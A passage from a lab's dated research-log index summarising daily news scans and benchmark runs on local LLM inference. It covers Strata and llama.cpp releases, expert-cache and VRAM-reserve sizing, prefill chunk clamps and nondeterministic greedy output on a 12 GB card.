day. **arXiv did not advance** (third frozen day), and **Reddit returned 403 on every endpoint for the sixth time in seven
days**.

**2026-10-31 &middot; [The resident budget is a clamp, not a lever - and the run that measured it is void on the chunk](RESIDENT-DECLARATION-2026-10-31.md)**
&ndash; 24 starts on the staged Q2_0 pack at `prefill=4096;reserve=900;cache=1500;resident=2/4/6/8`. The engine prints its
own clamp, so **granted = available commit &minus; 4.25 GiB**, verified **18 of 18** on the 2026-10-27 arms (declared 16
granted **5.29&ndash;10.18 GiB**, spread **4.89**, all clamped, all still `resident_pinned: true` - a smaller page-locked
block, *not* #4808's pageable fallback). Every rung costs **declared + 14.75 GiB** of free commit before it can bind.
**The clean pair, both honoured at 24.8 GiB free commit:** 2 GiB resident -> **374.9 prompt / 12.4 decode**; 8 GiB ->
**477.9 / 23.2**, answer text identical in all 24 arms. Read as a granted curve, that set is prompt **r=+0.929, +18.0
tok/s per GiB** and decode **r=+0.923** - but its low-rungs were clamped, so the decode number does not survive the
re-run below. **All 24 arms are void** because the engine granted chunk **2048** where 4096 was
declared, and **commit headroom decayed 24.87 -> 13.91 GiB within the run** (only the first two arms bound) - so the
next design needs the granted chunk declared from a probe and **one process per arm**. Both were built the same evening
(`control/resident_ladder_seq.py`) and the re-run honoured **every rung** (granted == declared in 12 of 12, chunk 2048,
cache 1.93 GiB), and then at **n=5 per rung on an idle card with 20 of 20 arms honoured**: **prefill 578 -> 645 (+12 %),
r=+0.933, +11.2 tok/s per GiB**, and **decode 62.2 -> 72.5 (+17 %), r=+0.763, +1.70 tok/s per GiB** - a decode slope that
**reproduces the 2026-10-27 granted curve exactly** from a different design, the lab's first cross-design reproduction of
a resident effect. Both earlier readings ("+87 % decode" and "flat") are withdrawn: the first came from clamped,
cache-starved rungs, the second from n=1-3. Greedy text was identical in 20 of 20 arms, accept 20-25 with no trend, and
**day-to-day offset is 12 %** (res2 decode 70.2 yesterday, 62.2 today at identical flags), so only within-run slopes are
quotable. Contention, not the engine, is the design risk: 4 of 12 arms in the first sequential run were destroyed by
concurrent renders, which is why a ladder now requires the card for its whole duration. The reserve sweep that followed
(`cache=auto`, resident 4 GiB, reserves 900/1536/2000, 9 arms, no voids) shows the reserve is a **~1:1 tax on the expert
cache**: cache **4.03 / 3.25 / 2.79 GiB**, decode **89.2 / 74.3 / 79.3 tok/s**, prefill up 2 % - so **900 MiB beats 2,000
by 12 % of decode**, and a GiB of cache is worth **~5x** a GiB of resident for decode (+8.6 vs +1.70 tok/s). **#4811
reproduces from the other side** (their 3,429->4,112 MiB at 1536 and 2,577 at 2,048 match our 3,328 and 2,857): "1536
restored the prompt rate" because their default was ~2 GiB, not because 1536 is special.

**2026-10-31 &middot; [Daily news scan: the vendor confirms the expert cache is what breaks greedy repeats, Colibri ships its first release in 25 days, and a closed-unmerged PR can still ship](NEWS-2026-10-31.md)**
&ndash; a **24.0 h** window (2026-10-30T14:30Z &rarr; 14:30Z today). **Strata's own 0.2.9 release notes name the cause of
this lab's oldest reproducibility puzzle**: `v0.2.9` (published **2026-10-31T08:02:32Z**, app 0.2.9, Control and every
engine **0.1.55**) states under *Known problems* that *"the expert cache ... moves experts between the CPU and the GPU
between requests; the two round differently"*, that `--set=--no-expert-cache=on` restored identity, that the price is
**8&ndash;10 % of decode on four R9700s and 58 % on one**, and that **`DS4_ASYNC_T=16` gave 20 of 20 identical answers**
&ndash; the same mechanism as Maya **#644** (2026-10-29) and llama.cpp **#25618**/**#31472**, so **three engines now agree**
and our 2026-10-08 MTP row is a **speed-and-letters** result that cannot be quoted as determinism. **llama.cpp #31472**
puts the sharpest case on our family: with `draft-dflash`/`draft-dspark` on a **qwen35moe** target, **184 of 184 drafts
accepted, zero rejects, and the output still differs by 8 lines**, fidelity **non-monotonic** in `p_min` &ndash;
a duplicate of **#25618**, whose condition is a **quantised** target (bf16 and ngram match) and which one reporter
reproduced at **RTX 5080 sm_120 with Qwen3.6-35B-A3B UD-Q4_K_M**. **Colibri shipped `v2.1.0`** (2026-10-31T12:50:50Z) &ndash;
the first release since v2.0.0 &ndash; with a **25.8 MB Windows CUDA archive**, native GGUF *"no conversion, no second
quantization"*, `compute 8.0 and newer` covering sm_120, **GGUF block formats on CUDA for Qwen3.6/3.8 chains**, **float16
KV by default**, Qwen3.8 at 262K decoding **9.6 &rarr; 45.7 tok/s**, and **#2509's Windows overlapped positional reads**,
the same change llama.cpp's **#26014** still has unmerged with *"one handle per thread: 2.22x"*. A Strata decode
"regression" (**#4778**) was **refuted from the source and retracted** &ndash; `nv_defaults.cpp` branches on `mj == 8 &&
mn == 6`, **never sm_89** &ndash; leaving **MTP acceptance 79&ndash;81 % &rarr; 70&ndash;75 %** and a triangle where
**0.1.55 reads +1 %** against 0.1.52. The auto expert cache **leaves headroom it does not need**: `--vram-reserve-mib 1536`
*raised* the granted cache **3,429 &rarr; 4,112 MiB** and restored 20K prefill **1,139 &rarr; 1,588 tok/s**, while
`--vram-elastic` did nothing and `Shared Usage` stayed flat. On Windows the resident budget is **one `cudaHostAlloc`**
(**#4808**): past the driver's limit it silently becomes pageable, `STRATA_PARTIAL_PIN` stops at **~20 GiB of 34.7** where
the arena pins **41 GiB in 43 slices** &ndash; a candidate cause for our declared-vs-granted gap. An **architecture-mismatched
engine fails every request** with *"unspecified launch failure"* (**#4662**), **291 GGUF repos** were created with one
tracked pack **moving revision at identical sizes**, **arXiv did not advance** (279 + 608, still dated 10-30), **YouTube
captions failed twice** so its one in-window upload is unread, and **Reddit failed a fifth time in six days**.

**2026-10-30 &middot; [Daily news scan: Strata ships 0.2.8 and switches the 12 GB routing default back off, llama.cpp's new cache policy collapses at the rung we measured, and our oldest error string gets a named cause](NEWS-2026-10-30.md)**
&ndash; a **24.0 h** window (2026-10-29T14:30Z &rarr; 14:30Z today). Strata **`v0.2.8` / engine `0.1.54`** published
**2026-10-29T22:40:43Z**, and its first effect here is a reversal: **the 0.2.7 routing speed-up is off again by default
on cards of 12 GB or less**, because *"your reports and our own checks tied it to repeated text in long sessions"* &ndash;
the action on the **+22.9 % perplexity** our 2026-10-28 file headlined, so the bump declaration is now the **absence** of
`STRATA_ROUTE_PRIOR`. It also fixes **#4474** (the expert cache leaves the reserve you asked for), **#4518** (the
conversation cache with the PLE table locked, Windows commit side untested) and **#4420** (a parked slot keeps the shared
prefix, **0.66 s against 3.3 s**), and all its rate rows are A6000 / R9700 / Arc / Radeon &ndash; **no row for this card**.
**llama.cpp's SLRU cache collapses at exactly the slot count our ladder occupies**: at **240 slots** (one token's experts)
**0.6 % hits and 8.8 tok/s** against LRU's **37.5 % / 12.9** with the same 53,284 tokens generated every run
(**#31421**), first bad commit **#30637 (b11732)**, and **#30848's fix was closed 2026-10-27 unmerged** &ndash; so `v0.8.0`
is past SLRU *and worse at the low end*, and our ladder (measured on pre-SLRU **b11480**) does not transfer to it.
**Our oldest error string got a cause**: `CUDA error: shared object initialization failed` plus `0xc0000409` on Windows
sm_120 is a **failed `cudaHostAlloc` that degrades silently to unpinned** and kills the first kernel launch with error 303
(Ollama **#17380**), told by one log line &ndash; `CUDA_Host` vs `CPU` &ndash; which makes our 2026-10-11 shared-memory
attribution one of two causes. **`T=0` differs 4/4 on 0.1.52 and 4/4 on 0.1.54** (Strata **#4673**), seed does nothing,
and the cell the reporter did not test &ndash; **single card, `--spec 0`, `--pipeline-windows 0`** &ndash; is ours, with a
30-second reproducer. **`--prefill auto` cannot exceed 8192** (`generate.cpp:706`/`:8704`): a 117.7K prompt takes
**108-127 s** against **58-64 s** at `auto:32768`, which reconciles our +8 % chunk result at 19,769 tokens and makes the
chunk optimum a function of prompt length. Also: a **305-tag registry audit** finds **7 official GGUF tags (2.3 %)**
functionally broken with **five matching a clean rebuild tensor for tensor** (arXiv **2609.05881**); llama.cpp **#31368**
adds the rollback guard and shows **Qwen3.8-27B MTP output byte-identical to no-speculation**, with **b12008** the tag that
carries both fixes; the **231 GB DeepSeek pack decision got tested** &ndash; unsloth and mrfakename packs fail, **ISTA
GSQ-RCO IQ2_XS loads**; Colibri silently truncates Cyrillic through a **16-byte buffer** with a confirmed fix; the first
**22.2 GB Kolibri-1** quant and a **17.5 GB Flint IQ3_M** appear on the Hub; **arXiv advanced** to 2026-10-30 (279 cs.CL +
608 cs.LG); one in-window YouTube upload offers a **10 %-of-expert-bytes** cache rule that our own ladder refutes and a
**32-token cache ceiling** that predicts no prefill gain while we measured one; **Reddit is down for the fourth time in
five days**; and **HN carried nothing on axis** for the first day since 10-27.

**2026-10-29 &middot; [Daily news scan: the reserve is a paging contract, CPU-lane experts make greedy output non-repeatable, and our own STAGE_TRIM null had a cause printed in the log](NEWS-2026-10-29.md)**
&ndash; a **24.0 h** window (2026-10-28T14:30Z &rarr; 14:30Z today). `--vram-reserve-mib` is not a tuning value but a
**threshold against WDDM paging**, and the engine never re-checks it (Strata **#4516**): on a **12 GB** card the identical
17,155-token request reads **843 tok/s at reserve 0** and **1,289 at 1024** &ndash; **+53 % from one variable** &ndash; with
a sweep of **100 &rarr; engine death, 500 &rarr; stalls, 758 &rarr; the engine's own floor, 1024 &rarr; best, 2048 &rarr;
fewer slots and no gain**. **That last row is our own 2026-10-27 result reproduced on another card**, and no recorded arm
breaks, since 900 and 1536 both sit above 758. **Host-resident experts make greedy output non-repeatable with the
placement held fixed** (Maya **#644**): **0** experts on the CPU lane is *"bit for bit, including `--parallel 2`"*, **329**
give **max |d| 2.3-3.0** and *"all three differ from token 0"*, and `--cpu-threads 1` does not help &ndash; the mechanism
behind a symptom we have carried since **2026-10-05**, and our runs are `--cpu-moe`. **Our `STRATA_STAGE_TRIM=1` null had
a cause in the log**: on one card the engine prints `--trim-stage-weights needs a layer split across GPUs (ignored)`, and on
a split `layer_split: auto` never trims the first card (`generate.cpp:3845`); with a fixed K it is **+9.6 % decode** and
**+16.9 % slots**, and the same 2026-10-29 **RTX 5070** report reproduces the **slot&rarr;chunk clamp** (`prompt chunk 7168,
not 8192 ... 1770 expert-cache slots ... borrows 1692`) and shows the engine **capping its own `cudaHostRegister` at 8 GiB
under WDDM** (arena 7 &rarr; 39 GiB takes decode **73.3 &rarr; 92.9**). Also: **Windows commit headroom exhausted by an
auto-sized RAM store** with **93 MB** of commit left (our binding gate, in the wild, and `--ple-io direct` named as the
lever); **NVFP4 on sm_120 reserves ~3.3 GiB of VRAM outside the allocator** via a TMA stack requirement; a **silent
spec-decode corruption fixed today in llama.cpp #31350 and present in no tag yet** (compare says `b11982` is 14 commits
behind); the **Windows pin cap stated as 50 % of RAM** by a second project, and raising it makes eviction worse;
**arXiv froze at 2026-10-27** (0 new listings), so two uncited papers were read &ndash; one showing **perplexity ranking a
functionally inverted model as less damaged than random pruning**, which is a caution on our own planned instrument; and
**HN carried the DeepSeek-V4.1-Flash paper**, six weeks old and never read here, with **890 bytes/token of global KV** and
**1/8 persistent**. **Reddit is down for the third time in four days** (now including the RSS path); **YouTube captions
work again** and one `--moe-cache-mib` recipe was mined (cache at **~a quarter of the expert bytes**, which is our
**24 %** rung).

**2026-10-28 &middot; [Daily news scan: Strata's 12 GB default costs 23 % perplexity, and llama.cpp finally has a versioned release carrying the cache policy our ladder cannot cross](NEWS-2026-10-28.md)**
&ndash; a **24.0 h** window (2026-10-27T14:30Z &rarr; 14:30Z today), and the biggest event arrived **24 minutes after the
previous scan closed**: Strata **`v0.2.7`** published **2026-10-27T14:54:42Z** with residency-biased routing **on by
default for cards of 13 GiB or less**, which is our card. On an RTX 3060 12 GB (IQ3_XXS, five paired runs against the
setting off) a story answer goes **46.2 &rarr; 53.1 tok/s** and code **45.7 &rarr; 62.5**, and the vendor states the
trade itself &ndash; *"it picks a slightly different set of experts, so the wording of answers changes"*. **The cost is
already measured, on another 12 GB card**: `STRATA_ROUTE_PRIOR` at **0 / 0.5 / 1.0 / 1.5 (the default)** gives
perplexity **2.874 / 2.906 / 3.018 / 3.530** (**+1.1 / +5.0 / +22.9 %**), top-1 **71.68 &rarr; 67.30 %**, argmax differing
on **8 &rarr; 19 %** of 8,192 teacher-forced positions, with byte-identical repeats &ndash; while speed goes **62.6 &rarr;
~102 tok/s** at a 1K prompt. **0.5 keeps most of the speed for ~1 % perplexity.** Our **414-check metric is saturated at
414/414** and cannot see a 23 % perplexity move at all, which makes teacher-forced log-probability the missing instrument.
Also: **llama.cpp `v0.8.0` (2026-10-28T12:47:51Z, not a prerelease)** is the **first versioned release past the 50/50 SLRU
expert cache (#30637)** that makes our staged `b11480` ladder untransferable; **`q8_0-q4_0` KV (our `k8v4`) is supported
but its FlashAttention kernel is not compiled into the default CUDA builds**, so that row would silently measure an f16
cache; the prompt chunk's cap is a **prompt-buffer** cap as well as a slot cap (**#4039**: bitwise-identical answers,
+18-24 % prompt on 8 GB cards, +8.0/10.8/9.5 % at 4K/16K/32K on a 4070 SUPER 12 GB); and **#4474** shows the engine
auto-sizing **2712 -> 3514** and **6254 -> 8146** slots past its own declared reserve, which is our gate rule 3 in the
wild. **Reddit returned HTTP 403** on every endpoint again; **YouTube captions are now blocked** by a bot check, so no
video was mined; HN's one on-axis item is an **import-once** cache bug (an engine evicting a replica the caller believed
was imported), not the bandwidth it was written about.

**2026-10-27 &middot; [Daily news scan: the prompt chunk is a borrowed resource, and the expert cache has a published break-even rule our own rows bracket](NEWS-2026-10-27.md)**
&ndash; a **24.0 h** window (2026-10-26T14:30Z &rarr; 14:30Z today). Yesterday's "the chunk is a silent 2-6x lever"
gained its mechanism and it is a **clamp**, not a setting: Strata **#4261**, on an **RTX 5070 12 GB** plus a 5060 Ti,
quotes the engine's own line &ndash; `prompt chunk 5376, not 8192: CUDA1 has 1128 expert-cache slots, and an 8192-token
chunk borrows 1128 of them` &ndash; and `STRATA_STAGE_TRIM=1` returning **2.54 GiB** moved the cache **1,128 &rarr;
2,115 slots**, the chunk **5,376 &rarr; 8,192** and decode **46.2 &rarr; 53.9 tok/s**. A YouTube video (**Kai,
2026-10-22**, second-hand) states the same threshold in other units: a cache helps only past **about a quarter of the
model's expert bytes**, break-even near an **85 % hit rate**, with every under-sized arm slower than no cache &ndash;
and applied to our pack's **16.875 GiB** of expert tensors that quarter is **4,320 MiB**, which is exactly where our own
ladder tops out (**5,376 MiB = 31 %**, 82.7-83.6 tok/s, +75 %). Its 85 % figure is **untestable against our rows**
because b11480 prints no cache line &ndash; which is itself the finding, and a new shortlist item. Also: three new
long-run failure modes with usable signatures (**#4304** non-finite logits after 2 d 23 h across ~2,800 requests with a
**5-token short-read tail**; **#4284** a **25K-token deadlock** where `/v1/models` still says *loaded*; **#4299** raw
tool-call markup on 0.1.50); llama.cpp merged **29 PRs** and its two loudest findings are negatives &ndash; the
**Windows prebuilt-lag report (#31085) is disputed in its own thread** by a reader who finds differing checksums, and
**#30848** closed with a protected-set **ramp from 0 % at 1x a token's experts to 50 % at 1.8x**, the same threshold as
the video; **ComfyUI v0.43.0** shipped **Dynamic VRAM KV caches part I** plus a **pinned-buffer steal race** fix whose
reproduction conditions are *"low VRAM and low RAM"* on Windows. **Reddit returned HTTP 403** from every endpoint and
carries no item today; arXiv advanced to the **2026-10-26** batch (**91 cs.CL + 167 cs.LG**).

**2026-10-26 &middot; [Daily news scan: the prompt chunk is a 2-6x lever the engine now moves silently, and 0.1.50 fixed the regression filed against it](NEWS-2026-10-26.md)**
&ndash; a **24.0 h** window (2026-10-25T14:30Z &rarr; 14:30Z today), and three independent reports land on one
knob: **prefill chunk size**. On an RTX 5090 D 24 GB, **`--prefill-chunk 16384` reads a 7,302-token prompt at
907.9 tok/s against 217.7 at the auto 8192 &ndash; 4.2x** (Strata **#4182**); on Windows, the DSV4.1 path reads
**40-130 tok/s** where the same card and engine on Linux read **1,300-2,200**, and `--set prefill-chunk=32768`
takes it **210-660** at a declared price of **685 experts of VRAM** (**#4219**); and 0.1.50 **silently clamps a
manually set `--prefill` to 512 tokens**, with a second reporter getting 512 while the request is *smaller* than
free VRAM (**#4164**). Our card is under 16 GB, so its post-bump default is **4096 &ndash; the smallest of the
three**. Meanwhile the reporter who filed the layer-split regression says **0.1.50 fixed it** (4x 1080 Ti
**+20 %**; on his weak-CPU rig `--remote-expert-opt` adds **+17 %**), and a second machine's full-surface A/B
finds **no regression** (TTFT &plusmn;0.2 % 4K-191K, a 75-minute soak, 0 engine restarts). Also in the file:
**conversation-cache reuse can fall to zero** two new ways (checkpoint density is bounded by the chunk, and the
deepest checkpoint is short by `<|im_end|>` + `\n`; concurrent prefill loses prefix cache on 0.2.6), the
**DeepSeek pack moved four commits without touching weights** &ndash; a chat-template fix with an offline
in-place patcher and a 0.972 GB vision projector &ndash; and **pack format is now a third axis** on that download
(Strata's Engram reader takes MXFP8/Q6_K/IQ4_NL, so Unsloth's Q5_K Engram does not load while ISTA's does).
llama.cpp merged 22 PRs to **b11900**, and **#31028's "+7 % TG" is withdrawn**: a Qwen3.8-family conversion made
with its merged tensors now **asserts at warm-up** (#31189). The arXiv index **advanced for the first time in
three days** with 192 papers; YouTube was reachable but had no in-window upload, so one 2026-10-12 video was
mined for its recipe.

**2026-10-25 &middot; [Daily news scan: Strata shipped twice, the 2-bit DeepSeek set is smaller than we recorded, and llama.cpp can read V4.1 but not our pack](NEWS-2026-10-25.md)**
&ndash; a **~22.75 h** window (2026-10-24T15:45Z &rarr; 14:30Z today). Strata shipped **twice, both
`prerelease: false`** - **`v0.2.5`** (10:06:04Z, engine + Control **0.1.50**) and **`v0.2.6`** (13:45:25Z,
DeepSeek + Control **0.1.51**, the Qwen engine packages byte-identical at 0.1.50, verified by asset size) - so
**the bump target moved off 0.1.48**, and three of its defaults land on a 12 GB card: **prompt chunks drop to
4096** (*"a cold 8K prompt is 9 % slower"*, agent decode +2 %), **the installer no longer carries an engine**,
and **the prompt path is now chosen by length instead of a timing guess** - *"the old timing guess changed
answers between runs"*, which is the mechanism behind this lab's four-day-old *"temperature 0 is not
seed-stable"* note, and it makes engine 0.1.50 the boundary for any determinism claim. The only same-machine
0.1.48-vs-0.1.50 pair (**#4054**, RTX 3090, identical flags) reads chat decode **86.9 &rarr; 99.0** and agent
**94.4 &rarr; 123.0** with **prefill identical to 0.2 %**, against the reporter's own **&plusmn;15 % cross-day
drift** caveat - so the defensible claim is *"no regression"*, not "faster". **#3965** supplies the day's
strongest evidence line from a second box (**RTX 5080, engine 0.1.49 built with
`CMAKE_CUDA_ARCHITECTURES=120`**): *"the same MTP arm moved **18 %** between sessions"* against a **3.3 %**
drafter effect. The DeepSeek V4.1 pack's README was rewritten today and gives **231.32 / 248.84 / 265.83 GB**
for IQ1_M / IQ2_XXS / IQ2_XS - not yesterday's **239 / 257 / 274 GB** - with **IQ2_XXS now "Recommended"** at
**100.0 %** of base task average, which `[INFERENCE]` puts at **231.7 GiB against `D:`'s 252.8 GiB**. And
**llama.cpp merged native DSV4.1 support (#31086)** while reading the Engram tables **inside** the model GGUF
(`llama-model-loader.cpp` has no `engram` path), so the ISTA pack's separate **110.6 GB** Engram file is a
layout upstream does not open: the "second engine" holds for the architecture, not for the download. Also
**#28633** and the source: **`GGML_CUDA_FA_ALL_QUANTS` is OFF by default and absent from the release
workflow**, so a quantised-KV row must name its binary's FA_QUANTS. **arXiv did not advance** (second frozen
day); **YouTube was unreachable** (WSL lost DNS; no Windows `yt-dlp`) so no video is ranked. Seven items,
cheapest first a **perf-counter read**; the new one is **`--kv k8v4` vs `--kv int8` at a fixed context** with
KV bytes per token read back. Reading only. **The scheduled 07:30 run is this file's own process** - proven by
its parent chain - so the "hung run" recorded on 10-23 and 10-24 was a run diagnosing itself, and nothing is
blocked.

**2026-10-24 &middot; [Daily news scan: Strata puts a 763B model on a 12 GB card, and the memory gaps turn out to be page tables](NEWS-2026-10-24.md)**
&ndash; a **~23.5 h** window (2026-10-23T15:10Z &rarr; 15:45Z today). Strata **`v0.2.4`** (2026-10-24T02:18:52Z)
runs **DeepSeek V4.1-Flash on one 12 GB card and 46-64 GB of RAM** &ndash; this box's shape &ndash; from
`ISTA-DASLab/DeepSeek-V4.1-Flash-1017-GSQ-RCO-GGUF` in **239 / 257 / 274 GB** sets, and its own rows are on our
card: *"RTX 5070 12 GB, 64 GB RAM - about 5 tokens/s (code), 231 tokens/s at 8K"*. **The Qwen engine did not
move**: every `strata-engine-0.1.48-*` asset is re-attached and the app stays 0.2.3, so yesterday's bump target is
unchanged. The two findings that matter more than the release: **#3952** is a same-machine A/B where 0.1.46 at
262K context spends the VRAM reserve (windows captured at **61 &rarr; 49 &rarr; 28 &rarr; 13 &rarr; 0 MiB free**,
then a restart) while **0.1.43.1 reaches 238,735 prompt tokens with zero warnings** &ndash; which means 0.2.3's new
**1536 MiB default masks a regression** &ndash; and **#3321** root-causes a 5x copy gap as **cold page tables**:
**pinned reused 26.3 GB/s, pageable fresh 2.28 GB/s**, against a 26.8 GB/s PCIe probe. llama.cpp merged **22** PRs
to **b11853**, including **#30804 chunked CUDA graphs** &ndash; on a card family where **#27330** documents **Xid
8** and a Windows **`0x133`** crash, with `GGML_CUDA_DISABLE_GRAPHS=1` as the workaround &ndash; and **#30966**
gives the expert cache a **`--moe-cache-cpu-share`** knob (**23.5 &rarr; 64.5 tok/s** on a 2080 Ti) while
**#30594** would read **Strata's own `.strp` profile format**, of which this lab holds a learned file. **arXiv did
not advance: zero new listings.** Seven ranked items, cheapest first a **perf-counter read**; the cheapest new one
is a **pinned-vs-fresh copy microbench**. Reading only. **The 07:30 run hung again** (`0x00041301`, PID 270136,
3.2 s of CPU in 7.4 h), so tomorrow's run will be skipped until it is ended.

**2026-10-23 &middot; [Daily news scan: Strata ships 0.2.3/0.1.48 with a measured row on this card, and the test-start failure turns out to be a pagefile](NEWS-2026-10-23.md)**
&ndash; the first full-day window in three (**~22.5 h**, 2026-10-22T16:20Z &rarr; 15:10Z today), and it contains
two releases: Strata **`v0.2.3`** (2026-10-23T07:44:52Z, engine packages **0.1.48**) and **`v0.2.3.1`**
(13:45:22Z, Control 0.1.48.1, no engine change). The claim that matters here is on our card: *"On an RTX 5070
12 GB PC (Gyro-S, first-reply speed, 5 rounds, median): the app's Work profile now uses 5 CPU workers and keeps
1536 MiB of video memory free, and the answer speed rose from 31 to 45 tokens per second"* &ndash; an
**app-default** change against 0.2.1, not an engine decode row. The bump gate closed from the vendor's side:
**#3683 closed** by *"raising the page file (commit-limit warning) and `--vram-reserve-mib` 700 -> 1536"*,
which is the **commit headroom** ceiling this lab measured on 2026-10-22, now shipped as the default. Two new
declaration items came with it: **#3813** (MTP/spec verify dies with CUDA 717 on **every** engine 0.1.41-0.1.48,
*"request #1 succeeds and request #2 fails"*) and **#3844** (`--spec 5` += +6.1 % on an sm_120 5060 Ti, but
`tune_knobs` caps at **[3, 4]**). The mlock fix's tag boundary is now exact rather than approximate: **b11826**
is the first tag containing `#30926`, newest **b11838**. llama.cpp merged **14** PRs, none on MoE or VRAM, and
the one on our axis is **#30663** (DFlash2 drafts now sample). **#30987** closed with the day's best mechanism:
with `--load-mode none`, CPU-kept experts occupy **GTT**, so it OOMs *"while VRAM stayed not full"* &ndash; the
**AMD twin of the WDDM shared segment**, a third ceiling no number the engine sizes itself from can see.
**Ollama `v0.40.9` is stable** and carries **`d3` decision models (2B/4B/9B/27B)** plus **Flint on Linux and
Windows**; **arXiv advanced a full day** with **222** new cs.CL/cs.LG listings, including a paper whose
conclusion is this lab's own rule &ndash; *"a reported speedup is not a portable property of a technique alone
but a joint function of technique, runtime, hardware contract, and workload regime."* **[RD] returned HTTP
403** to every endpoint (recorded as unreachable, not empty), **[HN]** had zero local-LLM stories in 22.5 h,
and **[YT]** produced one mineable 2026-10-09 video whose MTP claim is runnable on staged weights. Seven ranked
items, cheapest first a **perf-counter read**. Reading only. **The 07:30 scheduled run hung and is still
alive** (`0x00041301`), which will skip tomorrow's run until it is ended.

**2026-10-22 &middot; [Daily news scan (second run): the mlock fix merged, and the WDDM ceiling now has a number, a fix and a cliff](NEWS-2026-10-22.md)**
&ndash; a **2.5-hour** window on top of the morning's file, and it contains the one unblocking merge: llama.cpp
**#30926 "Fix #30793"** merged **14:00:59Z** (one file, **+14/-6**, zero comments) and **#30793 closed
14:16:22Z** &ndash; it locks **every distinct buffer a tensor was allocated in**, i.e. each chunk of a >4 GiB
split host buffer, instead of skipping `mlock`. The reporter confirmed it 19 hours before it merged, and the
newest tag **`b11819` (12:53:52Z) predates the merge by 67 minutes**, so the item becomes "run one tag
**>= b11820**" and declares **first-request TTFT before any warmup** plus **RSS at load** (residency moved:
~300 GB &rarr; ~270-280 GB, faulted back in during the first prefill). The **WDDM ceiling** from the morning's
file now has both sides measured: Strata **#3725** sizes its pinned complement from **commit capacity**, which
cannot see the shared segment, so **14.81 GiB pinned then a 26 KB `cudaMalloc` fails** and the message names
the token buffer; a DXGI `QueryVideoMemoryInfo(NON_LOCAL)` clamp to **10.97 GiB** is READY in **25 s**. And the
same class has a **measured cliff**: one engine lost its **entire 64.69 GiB** resident copy to a **~1.3 GiB**
plan shortfall, taking decode from **50-61 tok/s to 2.4 cold / 8.3 warm**. Two first-party GGUFs were created
**six seconds apart** &ndash; Flint (**21.78 GiB** Q4_K_M) and `Qwen3-Coder-30B-A3B-Instruct` (**16.75 GiB**
Q4_K_M, in a class we already screened at 204/221 and measured at 34-36 tok/s), which is the **cheaper** new
row. **Colibri corrected**: the merges are on `dev`, `main` has not moved since **2026-10-17**, so the ref a
probe builds from is now a declared variable. **arXiv did not advance** (zero 10-22 listings), two unread
papers sit on our axes, **[YT] produced no upload in 24 h**, **[HN] one story in 36 h**, and **[RD]** three
symptoms none of which survives a local test. Seven ranked items, cheapest first a **perf-counter read**.
Reading only.

**2026-10-22 &middot; [Daily news scan: the decode regression is in the server, not the engine, and the KV byte is the context cost](NEWS-2026-10-22a.md)**
&ndash; the beat is **broadened on Kevin's instruction** and every item is labelled **VRAM**, **MODEL** or
**ENGINE**, with a measured report preferred to an announcement. Two corrections of the previous file's own
headline: a **crossed server x engine test** on sm_70 (four combinations, same box, pack and argv) moves the
decode number **only when the server version changes** &ndash; 0.1.44.1 server + 0.1.47 engine **134.4 tok/s**
against 0.2.2 server + 0.1.44.1 engine **96.4** &ndash; and on **sm_89 + Windows 11** the loss does not
reproduce at all, the earlier -18 to -31 % having been the **App-bundled engine 0.1.45.3**. So a bump splits
into **engine (safe) and server (20-30 % on one box)**, both declared and read back. **Flint left the Mac**:
`ggml-org/Flint-GGUF` was created today with a **22.3 GiB Q4_K_M** of an Apache-2.0 **40B / 2.5B-active,
262K-context** model, on a llama.cpp merge from the night before &ndash; and that PR reports its **adaptive
expert-activation scaling costs 10-30 %**. The two issues that decide the blocked reference-model item both
landed: **Q4_K down-projection experts are refused** by the qwen36 path (**our staged pack's quantisation**,
112/256 experts and **133.9-154.7 tok/s** once patched) and **fp32 KV at 45 KB/token** caps context, with a
measured int8 prototype (3.56x fewer bytes, **28.4 &rarr; 99.3 tok/s** at 56K). On the widened VRAM axis:
**WDDM's pageable-locking pool is about half of RAM** (13.77-13.82 GB measured on a 32 GB box), free VRAM
creeps **2-6 MiB per long cold prompt** with no allocator to explain it, an auto layer split that leaves
**68 MiB** ends the engine, and **our card already has a vendor-measured matvec row**, which closes an idea
before it was queued. Seven ranked items, cheapest first a **one-minute GGUF header read**. Reading only.

**2026-10-21 &middot; [Daily news scan: 0.1.46 does not recover the decode loss on three architectures, and Strata's own speed numbers were three different measurements](NEWS-2026-10-21.md)**
&ndash; the file's first job is to **correct yesterday's headline**. **#3252** went 7 &rarr; 11 comments
with **three architectures** saying the same thing: **sm_86 RTX 3080 Ti 12 GB (our VRAM class) &minus;11 %
for 0.1.46 vs 0.1.45.3**, **sm_80 A100 &minus;15 % vs 0.1.44.1** with both suspect switches dead inside
&plusmn;5 %, and **sm_75 Linux &minus;6.7 to &minus;9.7 %** &ndash; where yesterday read one sm_120 table
as "not a speed change". **The only named mechanism is Linux-only** (with the 0.2.x file-tier defaults
off, 0.1.46.2 equals 0.1.42 within &plusmn;1.3 %), so a Windows bump is a genuine test of exemption.
**Strata v0.2.2 / engine 0.1.47** (feed `sequence` 107) also **audits its own speed numbers**: an agent
turn read **632 tok/s** in 0.2.0-beta against a real **50-75**, and some surfaces divided by the whole
request, reading **about half** &ndash; so never quote a Strata rate from a UI surface. **MTP never fires
on Windows on the qwen36 path** (**`drafts accepted 0 of 0`** against 73 % on Linux), with the
expert-placement bug traced to a clamp at **`q36_engine.cu:2897`** and **fp32-only KV** that refuses
`--kv` (**#3303**, **#3508**). New in the decision track: **H2O-Lightning-4B merged into
`llama-server`'s own `/v1/systemone`** (231 tasks, **2.4e-6** agreement; the wrong *type* moves
probabilities by **up to 0.33**) and **`pplx-decider`**, a 27B model whose library page claims
**85.7 % vs Jev's 84.5 %**. **Ollama promoted 0.40.7 to stable by renaming the tag**, keeping
`published_at` &ndash; so that field is not evidence a new build shipped. **Colibri merged 21 PRs
post-`v2.0.0`**, which turns our probe into a build. Seven ranked items, the "nothing moved" list, and
no download, engine, inference or benchmark. Reading only.
**Corrected the next day:** the -10 % class is **not architecture-dependent** &ndash; a crossed
server x engine test puts it in **`serve/server.py`**, while engine 0.1.47 is flat to slightly better, and
on **sm_89 + Windows 11** it does not reproduce at all. See [2026-10-22](NEWS-2026-10-22a.md).

**2026-10-20 &middot; [The cache ceiling is a floor value, and the engine clamps rather than refuses](../ai_bench/queue-20261016-shortlist/q2c-cache-ceiling-20261020.md)**
&ndash; the rung above 4,096, asked as a floor question. A **6,144 MiB** request does **not** fail: it comes up
in **11.6 s** and serves at **89-91 tok/s**, having silently granted about **5.6 GiB** and left **405-429 MiB**
free - faster than anything admissible, and **below the 0.5 GiB GPU floor**. Sweeping the rungs against the
